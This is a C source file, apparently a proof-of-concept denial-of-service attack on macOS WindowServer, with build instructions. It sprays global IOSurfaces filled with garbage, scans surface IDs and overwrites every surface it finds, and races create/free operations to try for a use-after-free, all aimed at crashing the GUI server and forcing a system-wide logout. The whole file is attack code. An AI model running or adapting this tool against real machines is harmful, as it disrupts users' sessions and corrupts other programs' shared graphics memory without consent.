/*
 * WindowServer DoS Attempt
 * 
 * WindowServer manages all GUI on macOS and uses IOSurface extensively.
 * If we can corrupt shared IOSurfaces, we might crash WindowServer.
 * 
 * This would cause forced logout = system-wide DoS
 * 
 * Build:
 *   clang -o ws_dos ws_dos.c -framework IOSurface -framework CoreFoundation \
 *         -framework CoreGraphics -framework ApplicationServices -lpthread
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <stdatomic.h>
#include <IOSurface/IOSurface.h>
#include <CoreGraphics/CoreGraphics.h>

static atomic_bool g_running = true;
static atomic_uint g_iterations = 0;

// Try to create surfaces that WindowServer might interact with
static IOSurfaceRef create_display_surface(int width, int height) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    
    int bpr = width * 4;
    int alloc = bpr * height;
    int bpe = 4;
    uint32_t format = 'BGRA';
    
    CFNumberRef wn = CFNumberCreate(NULL, kCFNumberIntType, &width);
    CFNumberRef hn = CFNumberCreate(NULL, kCFNumberIntType, &height);
    CFNumberRef bprn = CFNumberCreate(NULL, kCFNumberIntType, &bpr);
    CFNumberRef allocn = CFNumberCreate(NULL, kCFNumberIntType, &alloc);
    CFNumberRef bpen = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
    CFNumberRef formatn = CFNumberCreate(NULL, kCFNumberIntType, &format);
    
    CFDictionarySetValue(props, kIOSurfaceWidth, wn);
    CFDictionarySetValue(props, kIOSurfaceHeight, hn);
    CFDictionarySetValue(props, kIOSurfaceBytesPerRow, bprn);
    CFDictionarySetValue(props, kIOSurfaceAllocSize, allocn);
    CFDictionarySetValue(props, kIOSurfaceBytesPerElement, bpen);
    CFDictionarySetValue(props, kIOSurfacePixelFormat, formatn);
    
    // Mark as global for potential WindowServer visibility
    CFDictionarySetValue(props, kIOSurfaceIsGlobal, kCFBooleanTrue);
    
    IOSurfaceRef surface = IOSurfaceCreate(props);
    
    CFRelease(wn); CFRelease(hn); CFRelease(bprn);
    CFRelease(allocn); CFRelease(bpen); CFRelease(formatn);
    CFRelease(props);
    
    return surface;
}

// Spray global surfaces hoping WindowServer picks one up
static void *surface_spray_thread(void *arg) {
    (void)arg;
    
    // Common display resolutions
    int sizes[][2] = {
        {1920, 1080}, {2560, 1440}, {3840, 2160},  // Common displays
        {1440, 900}, {2880, 1800},  // MacBook
        {1512, 982}, {3024, 1964},  // MacBook Pro 14"
        {1728, 1117}, {3456, 2234}, // MacBook Pro 16"
    };
    int nsizes = sizeof(sizes) / sizeof(sizes[0]);
    
    while (atomic_load(&g_running)) {
        for (int i = 0; i < nsizes && atomic_load(&g_running); i++) {
            IOSurfaceRef surfaces[10];
            
            // Create batch
            for (int j = 0; j < 10; j++) {
                surfaces[j] = create_display_surface(sizes[i][0], sizes[i][1]);
                if (surfaces[j]) {
                    // Write garbage to surface
                    IOSurfaceLock(surfaces[j], 0, NULL);
                    void *base = IOSurfaceGetBaseAddress(surfaces[j]);
                    if (base) {
                        memset(base, 0xDE, IOSurfaceGetAllocSize(surfaces[j]));
                    }
                    IOSurfaceUnlock(surfaces[j], 0, NULL);
                }
            }
            
            atomic_fetch_add(&g_iterations, 10);
            
            // Small delay then destroy
            usleep(1000);
            
            for (int j = 0; j < 10; j++) {
                if (surfaces[j]) CFRelease(surfaces[j]);
            }
        }
    }
    return NULL;
}

// Try to lookup surfaces by ID (0-10000 range)
static void *surface_scan_thread(void *arg) {
    (void)arg;
    
    while (atomic_load(&g_running)) {
        for (uint32_t id = 0; id < 10000 && atomic_load(&g_running); id++) {
            IOSurfaceRef s = IOSurfaceLookup(id);
            if (s) {
                // Found a surface! Try to mess with it
                IOSurfaceLock(s, 0, NULL);
                void *base = IOSurfaceGetBaseAddress(s);
                size_t size = IOSurfaceGetAllocSize(s);
                
                if (base && size > 0) {
                    // Write pattern - might corrupt WindowServer surface
                    memset(base, 0xFF, size);
                }
                
                IOSurfaceUnlock(s, 0, NULL);
                CFRelease(s);
                
                printf("[!] Found and corrupted surface ID %u (size: %zu)\n", id, size);
            }
        }
    }
    return NULL;
}

// Rapid create/destroy with race
static void *race_thread(void *arg) {
    int thread_id = (int)(long)arg;
    IOSurfaceRef surfaces[50];
    
    while (atomic_load(&g_running)) {
        // Create
        for (int i = 0; i < 50; i++) {
            surfaces[i] = create_display_surface(1920, 1080);
        }
        
        // Race: access while freeing
        for (int i = 0; i < 50; i++) {
            if (surfaces[i]) {
                IOSurfaceRef s = surfaces[i];
                surfaces[i] = NULL;
                
                // Start async access
                IOSurfaceGetWidth(s);
                IOSurfaceGetHeight(s);
                
                // Free while potentially still in use
                CFRelease(s);
            }
        }
        
        atomic_fetch_add(&g_iterations, 50);
    }
    return NULL;
}

int main(int argc, char **argv) {
    int duration = 60;
    if (argc > 1) duration = atoi(argv[1]);
    
    printf("\n");
    printf("╔═══════════════════════════════════════════════════════════════╗\n");
    printf("║         WindowServer DoS Attempt via IOSurface                ║\n");
    printf("╠═══════════════════════════════════════════════════════════════╣\n");
    printf("║  This attempts to crash WindowServer by:                      ║\n");
    printf("║  1. Spraying global IOSurfaces matching display sizes         ║\n");
    printf("║  2. Scanning for existing surfaces and corrupting them        ║\n");
    printf("║  3. Racing surface operations to trigger UAF                  ║\n");
    printf("║                                                               ║\n");
    printf("║  If successful: System-wide logout (forced session end)       ║\n");
    printf("╚═══════════════════════════════════════════════════════════════╝\n\n");
    
    printf("[*] Starting surface spray threads...\n");
    printf("[*] Starting surface scanner...\n");
    printf("[*] Starting race threads...\n");
    printf("[*] Running for %d seconds...\n\n", duration);
    
    pthread_t spray[4], scanner, race[4];
    
    for (int i = 0; i < 4; i++) {
        pthread_create(&spray[i], NULL, surface_spray_thread, NULL);
        pthread_create(&race[i], NULL, race_thread, (void*)(long)i);
    }
    pthread_create(&scanner, NULL, surface_scan_thread, NULL);
    
    for (int t = 0; t < duration; t++) {
        sleep(1);
        printf("\r[%2d/%2ds] Surfaces created: %-10u", 
               t + 1, duration, atomic_load(&g_iterations));
        fflush(stdout);
    }
    
    atomic_store(&g_running, false);
    
    for (int i = 0; i < 4; i++) {
        pthread_join(spray[i], NULL);
        pthread_join(race[i], NULL);
    }
    pthread_join(scanner, NULL);
    
    printf("\n\n[*] Completed. If you're still here, WindowServer didn't crash.\n");
    
    return 0;
}
